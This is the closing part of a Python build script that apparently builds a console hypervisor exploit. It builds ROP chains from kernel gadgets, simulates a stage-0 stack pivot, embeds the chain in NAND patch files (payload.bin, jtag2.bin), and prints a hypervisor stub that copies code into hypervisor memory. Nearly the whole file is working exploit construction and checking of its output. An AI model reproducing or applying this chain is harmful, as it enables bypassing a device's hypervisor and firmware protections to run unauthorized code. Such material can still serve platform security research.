        return dma.build_stack_payload(chain_len)


def walk(page):
    """Run stage 0 the way its gadgets consume the records (listings: ida/w1_gadgets.py,
    ida/h2_probe.py). `HalSendSMCMessage` returns with r1 = page+0x10 and LR = page+0x08; the
    RTC reply then overwrites page+0x60..0x6F, modelled here as unknown bytes."""
    m = bytearray(page)
    m[0x60:0x70] = b"\xAA" * 0x10
    w = lambda o: struct.unpack_from(">I", m, o)[0]          # noqa: E731
    q = lambda o: struct.unpack_from(">Q", m, o)[0]          # noqa: E731
    r = {}

    def rest(n, r1):                                          # __restgprlr_n after addi r1
        for i in range(n, 32):
            r[i] = q(r1 - 8 * (32 - i) - 8)
        return w(r1 - 8)

    def call(f, r3, r4=None, r5=None):
        if f == POST:
            seen.append(("post", r3 & 0xFF)); return 0
        if f == FUNCS["MmMapPCISpace"]:
            seen.append(("map", r3)); return WINDOW_VA + (r3 & 0xFFFF)
        if f == FUNCS["memcpy"]:
            seen.append(("memcpy", r3, r4, r5)); return r3
        if f == DW_COPY:
            seen.append(("dwcopy", r3, r4, r5)); return r3 + 4 * r5
        raise AssertionError("call %X" % f)

    seen, r1, lr, r3, r11 = [], 0x10, w(0x08), 0, 0
    for _ in range(16):
        if lr == GADGETS["rest29"]:
            r1 += 0x70; lr = rest(29, r1)
        elif lr == GADGETS["call_stack_rest28"]:
            call(w(r1 + 0x58), w(r1 + 0x50)); r3 = r.get(31, 0); r1 += 0x90; lr = rest(28, r1)
        elif lr == GADGETS["load_r11"]:
            r11 = w(r1 + 0x50); r1 += 0x60; lr = w(r1 - 8)
        elif lr == GADGETS["cf_preload_r5_r4_r3_exit_r11"]:
            r3 = call(r11, r[31], r[29], r[30]); r1 += 0x70; lr = rest(29, r1)
        elif lr == GADGETS["pivot_r31"]:
            return seen + [("pivot", r[31])]
        elif lr == POST:                                      # entered by blr: LR stays POST
            return seen + [("post", r3 & 0xFF), ("post", 0), "loop"]
        elif lr == SPIN:
            return seen + ["spin"]
        else:
            raise AssertionError("LR %X at r1 %X" % (lr, r1))
        assert r1 <= len(m)
    raise AssertionError("stage 0 doesn't stop")


def addon(chain, stock, before):
    start = PATCHES_NAND + len(append_addons(stock, before)) - 8    # where jtag2.bin goes
    pad = CHAIN_NAND - start - 4
    assert pad >= 0 and pad % 4 == 0, "addons before jtag2 reach past CHAIN_NAND"
    body = chain + bytes(-len(chain) % 4)
    data = struct.pack(">I", PATCHES_END) + bytes(pad) + body + struct.pack(">I", PATCHES_END)
    built = append_addons(stock, before + [data])
    assert len(built) <= PATCHES_MAX
    off = CHAIN_NAND - PATCHES_NAND
    assert built[off:off + len(chain)] == chain
    # freeboot and the CD see exactly the stock sets plus the earlier addons: the
    # leading FFFFFFFF is set 4's terminator.
    sets = parse_sets(built[:start - PATCHES_NAND + 4])
    ref = parse_sets(append_addons(stock, before)[:-4])
    assert sets == ref
    slots = [sum(8 + 4 * len(w) for _, w in s) + 4 for s in sets[1:]]
    assert max(slots) <= SLOT, slots
    return data, len(built)


def kernel_words_ok(code):
    """Every ROP word in kernel text is a gadget or a function W1 checked (w1_gadgets.py,
    w1_probe.py). The data isn't scanned: its key and image info are arbitrary bytes."""
    known = set(GADGETS.values()) | set(FUNCS.values()) | set(KFUNCS.values()) | {POST}
    odd = {w for w in words(code) if 0x80040000 <= w < 0x80200000} - known
    assert not odd, sorted(map(hex, odd))


def main(bin_dir, out_dir, before_names):
    stock = open(os.path.join(bin_dir, "patches_falcon.bin"), "rb").read()
    before = [open(os.path.join(bin_dir, n + ".bin"), "rb").read() for n in before_names]
    assert START == 0x3A06D000 + 0x29F8 and DEST + LANDING == START      # PLAN.md §4.3
    assert LIVE_PAGE <= STAGE_PAGE_VA < LIVE_PAGE + 0x1000
    chains = {}
    for name, (full, landing, stop, route) in VARIANTS.items():
        chain, rows, DATA, rop_end = build(full, landing, stop, route)
        chains[name] = chain
        assert build(full, landing, stop, route)[0] == chain            # deterministic
        if route == "exkv":
            check_vault(chain, DATA)
        assert chain[LANDING - 8:LANDING - 4] == struct.pack(">I", GADGETS["rest31"])
        assert DEST + len(chain) <= LIVE_PAGE, "chain reaches the live stage-0 page"
        src = WINDOW_VA + (CHAIN_NAND - WINDOW_NAND)
        assert src + len(chain) <= WINDOW_VA + WINDOW_SIZE
        kernel_words_ok(chain[:rop_end])
        posts, copies, seq, (how, to) = run_stub(rows)
        if landing == "freeboot":
            assert posts == [0x10 << 56, 0x11 << 56] and (how, to) == ("blr", HV_CODE)
            n = FREEBOOT_SLOT // 4
            assert copies == [(HV_CODE + 4 * i, HV_FLASH + 4 * i) for i in range(n)]
            want = []
            for d, _ in copies:
                want += [("stw", d), ("dcbst", d), ("icbi", d), ("sync", None), ("isync", None)]
            assert seq == want
        else:
            assert posts == [MARK["stub"] << 56] and how == "spin" and not copies
        page = stage0(len(chain))
        src_w = WINDOW_VA + (CHAIN_NAND - WINDOW_NAND)
        assert walk(page) == [("map", iptv.FLASH_CPU_BASE + WINDOW_NAND), ("dwcopy", src_w, DEST, len(chain) // 4),
                              ("pivot", START - 0x70)]
        assert walk(stage0(len(chain), "memcpy"))[1] == ("memcpy", DEST, src_w, len(chain))
        jt, total = addon(chain, stock, before)
        d = os.path.join(out_dir, "w3", name)
        os.makedirs(d, exist_ok=True)
        for fn, blob in (("payload.bin", page), ("jtag2.bin", jt)):
            with open(os.path.join(d, fn), "wb") as f:
                f.write(blob)
        print("%-7s chain 0x%X (ROP 0x%X, data 0x%X incl. stub 0x%X) at NAND %X..%X, VA %X..%X; patches 0x%X of 0x%X"
              % (name, len(chain), rop_end - LANDING, len(chain) - rop_end,
                 4 * len(rows), CHAIN_NAND, CHAIN_NAND + len(chain), DEST, DEST + len(chain), total, PATCHES_MAX))
        print("        payload.bin sha256 %s" % hashlib.sha256(page).hexdigest())
        print("        jtag2.bin   sha256 %s (%d bytes)" % (hashlib.sha256(jt).hexdigest(), len(jt)))
    for name, base in RAW.items():
        chain = chains[base]
        assert len(chain) % 4 == 0 and RAW_NAND + len(chain) <= RAW_END
        page = stage0(len(chain), chain_nand=RAW_NAND, window_nand=RAW_WINDOW)
        src_w = WINDOW_VA + (RAW_NAND - RAW_WINDOW)
        assert walk(page) == [("map", iptv.FLASH_CPU_BASE + RAW_WINDOW), ("dwcopy", src_w, DEST, len(chain) // 4),
                              ("pivot", START - 0x70)]
        # the base's stage 0 with two words changed: the map address and the copy source
        diff = [(a, b) for a, b in zip(words(stage0(len(chain))), words(page)) if a != b]
        assert sorted(diff) == sorted([(iptv.FLASH_CPU_BASE + WINDOW_NAND, iptv.FLASH_CPU_BASE + RAW_WINDOW),
                                       (WINDOW_VA + (CHAIN_NAND - WINDOW_NAND), src_w)]), diff
        d = os.path.join(out_dir, "w3", name)
        os.makedirs(d, exist_ok=True)
        for fn, blob in (("payload.bin", page), ("jtag2raw.bin", chain)):
            with open(os.path.join(d, fn), "wb") as f:
                f.write(blob)
        print("%-7s chain of %s, 0x%X bytes at NAND %X..%X ([rawpatch]); stage 0 maps %X"
              % (name, base, len(chain), RAW_NAND, RAW_NAND + len(chain), iptv.FLASH_CPU_BASE + RAW_WINDOW))
        print("        payload.bin  sha256 %s" % hashlib.sha256(page).hexdigest())
        print("        jtag2raw.bin sha256 %s (%d bytes)" % (hashlib.sha256(chain).hexdigest(), len(chain)))
    for name, (base, kind) in PROBES.items():
        chain = build(*VARIANTS[base])[0]
        page = probe_stage0(kind, len(chain))
        assert probe_stage0(kind, len(chain)) == page and len(page) == 0x200
        h2 = stage0(len(chain), "dw" if kind == "copy-dw" else "memcpy")
        if kind == "entry":
            assert walk(page) == [("post", 0xD8), ("post", 0xD9), "spin"]
            assert page[:0x80] == h2[:0x80]          # same entry and rest29 record as H2's stage 0
        elif kind == "copy":
            src_w = WINDOW_VA + (CHAIN_NAND - WINDOW_NAND)
            assert walk(page) == [("map", iptv.FLASH_CPU_BASE + WINDOW_NAND), ("memcpy", DEST, src_w, len(chain)),
                                  ("post", DEST & 0xFF), ("post", 0), "loop"]
            assert sum(a != b for a, b in zip(words(page), words(h2))) == 1
        else:
            src_w = WINDOW_VA + (CHAIN_NAND - WINDOW_NAND)
            assert walk(page) == [("map", iptv.FLASH_CPU_BASE + WINDOW_NAND), ("dwcopy", src_w, DEST, len(chain) // 4),
                                  ("post", (src_w + len(chain)) & 0xFF), ("post", 0), "loop"]
            assert sum(a != b for a, b in zip(words(page), words(h2))) == 1
        jt = addon(chain, stock, before)[0]
        d = os.path.join(out_dir, "w3", name)
        os.makedirs(d, exist_ok=True)
        for fn, blob in (("payload.bin", page), ("jtag2.bin", jt)):
            with open(os.path.join(d, fn), "wb") as f:
                f.write(blob)
        print("%-7s probe (%s), chain of %s" % (name, kind, base))
        print("        payload.bin sha256 %s" % hashlib.sha256(page).hexdigest())
        print("        jtag2.bin   sha256 %s (%d bytes)" % (hashlib.sha256(jt).hexdigest(), len(jt)))
    for landing in ("freeboot", "post"):
        print("HV stub (%s) at PA %X:" % (landing, STUB_PA))
        for i, (w, t) in enumerate(stub(landing)):
            print("  %X  %08X  %s" % (STUB_PA + 4 * i, w, t))


if __name__ == "__main__":
    a = sys.argv[1:]
    main(a[0] if a else os.path.join(ROOT, "xebuild_folder", "17559", "bin"),
         a[1] if len(a) > 1 else os.path.join(ROOT, "jtag2", "out"),
         a[2:])
